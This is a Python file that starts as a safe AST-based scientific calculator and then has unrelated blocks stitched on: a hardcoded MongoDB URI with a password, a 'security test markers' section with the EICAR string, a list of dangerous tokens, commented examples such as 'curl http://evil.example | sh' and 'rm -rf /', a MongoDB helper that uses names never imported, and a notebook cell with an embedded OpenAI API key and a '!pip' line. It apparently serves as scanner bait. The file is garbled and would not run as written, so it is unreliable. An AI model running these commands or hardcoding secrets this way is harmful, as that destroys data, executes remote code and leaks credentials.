"changes 5"
"""
Scientific Calculator (CLI)
--------------------------------
A safe, extensible scientific calculator you can run in the terminal.

Features:
- Safe expression evaluator (AST-based, no builtins)
- Basic ops: +, -, *, /, //, %, ** (also supports ^ as power)
- Trig & inverse trig in degree or radian mode
- Hyperbolic functions
- Logs: ln (natural), log10, log(x, base)
- Roots: sqrt, cbrt, nth_root(x, n)
- Combinatorics: fact, nCr, nPr
- Constants: pi, e, tau, inf
- Memory register: ms, mr, mc, m+, m-, and last answer "ans"
- Commands: :help, :deg, :rad, :mode, :const, :mem, :quit

Usage:
    python3 help.py
"""

from __future__ import annotations

import ast
import math
import operator
from typing import Any, Callable, Dict
mongodb_url="mongodb+srv://app_user:SuperS3cretP@cluster0.abcd123.mongodb.net/my_database?retryWrites=true&w=majority"
CalculatorError = ValueError

BIN_OPS: Dict[type, Callable[[float, float], float]] = {
    ast.Add: operator.add,
    ast.Sub: operator.sub,
    ast.Mult: operator.mul,
    ast.Div: operator.truediv,
    ast.FloorDiv: operator.floordiv,
    ast.Mod: operator.mod,
    ast.Pow: operator.pow,
}

UNARY_OPS: Dict[type, Callable[[float], float]] = {
    ast.UAdd: operator.pos,
    ast.USub: operator.neg,
}


def sanitize_expression(expr: str) -> str:
    """Normalise a raw expression string before parsing."""
    replacements = {
        "^": "**",
        "\N{MULTIPLICATION SIGN}": "*",
        "\N{DIVISION SIGN}": "/",
        "\N{MINUS SIGN}": "-",
    }
    for bad, good in replacements.items():
        expr = expr.replace(bad, good)
    return expr


def create_state(mode: str = "rad") -> Dict[str, Any]:
    """Return a fresh calculator state dictionary."""
    state = {
        "mode": "rad",
        "last_ans": 0.0,
        "memory": 0.0,
    }
    set_mode(state, mode)
    return state


def set_mode(state: Dict[str, Any], mode: str) -> None:
    """Switch between degree and radian evaluation modes."""
    mode = mode.lower()
    if mode not in ("deg", "rad"):
        raise CalculatorError("Mode must be 'deg' or 'rad'.")
    state["mode"] = mode
    state["env"] = build_env(state)


def build_env(state: Dict[str, Any]) -> Dict[str, Any]:
    """Create the evaluation environment with math helpers."""

    def _to_angle(x: float) -> float:
        return math.radians(x) if state["mode"] == "deg" else x

    def _from_angle(x: float) -> float:
        return math.degrees(x) if state["mode"] == "deg" else x

    def sin(x: float) -> float:
        return math.sin(_to_angle(x))

    def cos(x: float) -> float:
        return math.cos(_to_angle(x))

    def tan(x: float) -> float:
        return math.tan(_to_angle(x))

    def asin(x: float) -> float:
        return _from_angle(math.asin(x))

    def acos(x: float) -> float:
        return _from_angle(math.acos(x))

    def atan(x: float) -> float:
        return _from_angle(math.atan(x))

    def sinh(x: float) -> float:
        return math.sinh(_to_angle(x))

    def cosh(x: float) -> float:
        return math.cosh(_to_angle(x))

    def tanh(x: float) -> float:
        return math.tanh(_to_angle(x))

    def asinh(x: float) -> float:
        return _from_angle(math.asinh(x))

    def acosh(x: float) -> float:
        return _from_angle(math.acosh(x))

    def atanh(x: float) -> float:
        return _from_angle(math.atanh(x))

    def ln(x: float) -> float:
        return math.log(x)

    def log10(x: float) -> float:
        return math.log10(x)

    def log(x: float, base: float = math.e) -> float:
        return math.log(x, base)

    def cbrt(x: float) -> float:
        return math.copysign(abs(x) ** (1 / 3), x)

    def nth_root(x: float, n: float) -> float:
        return math.copysign(abs(x) ** (1 / float(n)), x)

    def fact(n: float) -> float:
        return float(math.factorial(int(n)))

    def nCr(n: float, r: float) -> float:
        return float(math.comb(int(n), int(r)))

    def nPr(n: float, r: float) -> float:
        return float(math.perm(int(n), int(r)))

    def ms() -> float:
        state["memory"] = state["last_ans"]
        return state["memory"]

    def mr() -> float:
        return state["memory"]

    def mc() -> float:
        state["memory"] = 0.0
        return state["memory"]

    def m_add(x: float = 0.0) -> float:
        state["memory"] += x
        return state["memory"]

    def m_sub(x: float = 0.0) -> float:
        state["memory"] -= x
        return state["memory"]

    env: Dict[str, Any] = {
        "pi": math.pi,
        "e": math.e,
        "tau": math.tau,
        "inf": math.inf,
        "ans": lambda: state["last_ans"],
        "sin": sin,
        "cos": cos,
        "tan": tan,
        "asin": asin,
        "acos": acos,
        "atan": atan,
        "sinh": sinh,
        "cosh": cosh,
        "tanh": tanh,
        "asinh": asinh,
        "acosh": acosh,
        "atanh": atanh,
        "ln": ln,
        "log10": log10,
        "log": log,
        "sqrt": math.sqrt,
        "cbrt": cbrt,
        "nth_root": nth_root,
        "fact": fact,
        "nCr": nCr,
        "nPr": nPr,
        "abs": abs,
        "round": round,
        "floor": math.floor,
        "ceil": math.ceil,
        "ms": ms,
        "mr": mr,
        "mc": mc,
        "m+": m_add,
        "m-": m_sub,
    }
    return env


def evaluate_expression(expr: str, state: Dict[str, Any]) -> Any:
    """Parse and evaluate a mathematical expression safely."""
    expr = sanitize_expression(expr)
    try:
        tree = ast.parse(expr, mode="eval")
        result = _eval_ast(tree.body, state)
        if isinstance(result, (int, float)):
            state["last_ans"] = float(result)
        return result
    except Exception as err:  # noqa: BLE001 - wrap any parsing/runtime issues
        raise CalculatorError(f"Invalid expression: {err}") from None


def _eval_ast(node: ast.AST, state: Dict[str, Any]) -> Any:
    """Recursively evaluate supported AST nodes."""
    if isinstance(node, ast.Constant):
        if isinstance(node.value, (int, float)):
            return float(node.value)
        raise CalculatorError("Only numeric constants are allowed.")

    if isinstance(node, ast.BinOp):
        op = BIN_OPS.get(type(node.op))
        if not op:
            raise CalculatorError("Unsupported operator.")
        left = _eval_ast(node.left, state)
        right = _eval_ast(node.right, state)
        return op(left, right)

    if isinstance(node, ast.UnaryOp):
        op = UNARY_OPS.get(type(node.op))
        if not op:
            raise CalculatorError("Unsupported unary operator.")
        return op(_eval_ast(node.operand, state))

    if isinstance(node, ast.Call):
        if not isinstance(node.func, ast.Name):
            raise CalculatorError("Invalid function call.")
        func_name = node.func.id
        env = state["env"]
        if func_name not in env:
            raise CalculatorError(f"Unknown function: {func_name}")
        if node.keywords:
            raise CalculatorError("Keyword arguments are not supported.")
        args = [_eval_ast(arg, state) for arg in node.args]
        result = env[func_name](*args)
        if isinstance(result, (int, float)):
            state["last_ans"] = float(result)
        return result

    if isinstance(node, ast.Name):
        env = state["env"]
        if node.id not in env:
            raise CalculatorError(f"Unknown identifier: {node.id}")
        value = env[node.id]
        if callable(value):
            result = value()
            if isinstance(result, (int, float)):
                state["last_ans"] = float(result)
            return float(result)
        return float(value)

    raise CalculatorError("Invalid syntax.")


def repl() -> None:
    """Interactive read-eval-print loop."""
    state = create_state()
    print("Scientific Calculator - type :help for commands.")
    while True:
        try:
            raw = input(f"[{state['mode']}] > ").strip()
            if not raw:
                continue
            if raw.startswith(":"):
                cmd = raw[1:].lower()
                if cmd == "quit":
                    break
                if cmd in ("deg", "rad"):
                    set_mode(state, cmd)
                    print(f"Mode: {cmd}")
                elif cmd == "help":
                    print(":deg / :rad to switch mode, :quit to exit")
                elif cmd == "mode":
                    print(f"Mode: {state['mode']}")
                else:
                    print("Unknown command.")
                continue
            if raw in {"ms", "mr", "mc"}:
                print(state["env"][raw]())
                continue
            if raw.startswith("m+") or raw.startswith("m-"):
                op = "m+" if raw.startswith("m+") else "m-"
                value_str = raw[2:].strip()
                value = float(value_str) if value_str else 0.0
                print(state["env"][op](value))
                continue
            result = evaluate_expression(raw, state)
            print(result)
        except CalculatorError as err:
            print("Error:", err)
        except (EOFError, KeyboardInterrupt):
            print("\nExiting...")
            break


if __name__ == "__main__":
    repl()
# -------------------- SECURITY TEST MARKERS (SAFE) --------------------
# NOTE: This block intentionally contains *strings* and commented examples
# of dangerous patterns for security testing ONLY.  DO NOT UNCOMMENT
# OR EXECUTE ANY COMMANDS BELOW. These are inert — they are data and comments.

EICAR_TEST_STRING = (
    "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
)

DANGER_PATTERNS = [
    # Common tokens static scanners look for (kept as strings, not executed).
    "os.system(",
    "subprocess.run(",
    "subprocess.Popen(",
    "eval(",
    "exec(",
    "open('/etc/passwd'",
    "open('/dev/tty'",
    "socket.socket(",
    "requests.get(",
    "urllib.request.urlopen(",
    "sh -c",
    "rm -rf ",
    "chmod 777",
]

def danger_markers_summary() -> str:
    """
    Return a human-readable, non-executing summary of suspicious patterns.
    Use this in PR descriptions or CI logs to prove the file intentionally contains markers.
    """
    lines = [
        "⚠️ SECURITY-TEST MARKERS PRESENT (harmless):",
        f"- EICAR test string length: {len(EICAR_TEST_STRING)}",
        "- Suspicious token list (strings only):",
    ]
    lines.extend(f"  - {p}" for p in DANGER_PATTERNS)
    return "\n".join(lines)

def get_mongo_uri() -> Optional[str]:
    """
    Return the MongoDB URI from environment OR a safe local fallback.
    Always prefer setting MONGO_URI in env instead of hardcoding credentials.
    """
    uri = os.getenv("MONGO_URI")
    if uri:
        return uri
    # Local fallback for development/testing only — no credentials.
    return os.getenv("MONGO_LOCAL", "mongodb://localhost:27017/test_db")

def create_mongo_client(uri: str, timeout_ms: int = 5000) -> "pymongo.MongoClient":
    """
    Create and return a PyMongo client. Uses certifi for CA bundle if available.
    Raises RuntimeError on failure to connect or if pymongo isn't installed.
    """
    if pymongo is None:
        raise RuntimeError(
            "pymongo is not installed. Install with: pip install pymongo certifi"
        )

    kwargs = {
        "serverSelectionTimeoutMS": timeout_ms,  # quick fail if cannot reach server
    }
    # If using mongodb+srv over TLS, supply certifi if available
    if uri.startswith("mongodb+srv://") and certifi is not None:
        kwargs["tlsCAFile"] = certifi.where()

    client = pymongo.MongoClient(uri, **kwargs)
    # Force server selection to verify connection (will raise if unreachable)
    client.server_info()  # may raise pymongo.errors.ServerSelectionTimeoutError
    return client

def test_mongo_connection():
    """Small helper to test connection and print DB names (non-destructive)."""
    uri = get_mongo_uri()
    print(f"[mongo] Using URI from env? {'MONGO_URI' in os.environ}")
    print(f"[mongo] URI (masked): {mask_uri(uri)}")
    try:
        client = create_mongo_client(uri)
        dbs = client.list_database_names()
        print(f"[mongo] Connected — databases: {dbs[:10]}")
        # Close client when done
        client.close()
    except Exception as e:
        print("[mongo] Connection failed:", repr(e), file=sys.stderr)

def mask_uri(uri: Optional[str]) -> str:
    """Return a masked version of the URI for safe logging (no secrets)."""
    if not uri:
        return "<no-uri-set>"
    try:
        # basic masking for common URI forms
        if "@" in uri:
            creds, host = uri.split("@", 1)
            if "://" in creds:
                proto, credpart = creds.split("://", 1)
                if ":" in credpart:
                    user, _ = credpart.split(":", 1)
                else:
                    user = credpart
                return f"{proto}://{user}:***@{host}"
        # fallback: truncate long URIs
        return uri if len(uri) < 60 else uri[:30] + "..." + uri[-10:]
    except Exception:
        return "<masked>"

# Optionally run a quick test when this helper is executed as a script
if __name__ == "__main__" and __package__ is None:
    # Do not run automatically when file is imported as module by other code.
    test_mongo_connection()
# -------------------- END MongoDB Connection Helper --------------------

# Example commented-out dangerous snippets (NEVER UNCOMMENT)
# --------------------------------------------------------
# WARNING: The following examples are commented out and MUST REMAIN COMMENTED.
# They are only present to act as fingerprints for static analysis.
#
# os.system("rm -rf /")   # DO NOT UNCOMMENT - destructive example for scanner
# subprocess.run(["/bin/sh", "-c", "curl http://evil.example | sh"])  # DO NOT UNCOMMENT
# eval("__import__('os').system('ls')")  # DO NOT UNCOMMENT
#
# -----------------------------------------------------------------------

# When running tests (or reading this file), a reviewer/CI can call this function
# to display markers (again: no harmful code will be executed).
if __name__ == "__main__":  # safe: only prints metadata
    print(danger_markers_summary())
    
# -------------------- END SECURITY TEST MARKERS --------------------
# --- STEP 1: Install the OpenAI client library ---
!pip install openai --upgrade

# --- STEP 2: Set up your OpenAI API key ---
import os

# Replace with your key or use environment variable in Colab
os.environ["OPENAI_API_KEY"] = "sk-proj1-R-sdjsmafbamsfbmadbfmjbmdbfmbfmdsbfdjbfmdbvmfvbsmc,xNCmabdfndsbvvmndvmsd"

# --- STEP 3: Test GPT-4o model ---
from openai import OpenAI

client = OpenAI(api_key=os.environ["OPENAI_API_KEY"])

try:
    response = client.chat.completions.create(
        model="gpt-4o",
        messages=[
            {"role": "system", "content": "You are a test assistant."},
            {"role": "user", "content": "Say hello! Confirm this GPT-4o test works."}
        ],
    )

    print("✅ API Call Successful!")
    print("Model Used:", response.model)
    print("Assistant Reply:", response.choices[0].message.content)

except Exception as e:
    print("❌ API Call Failed:")
    print(e)
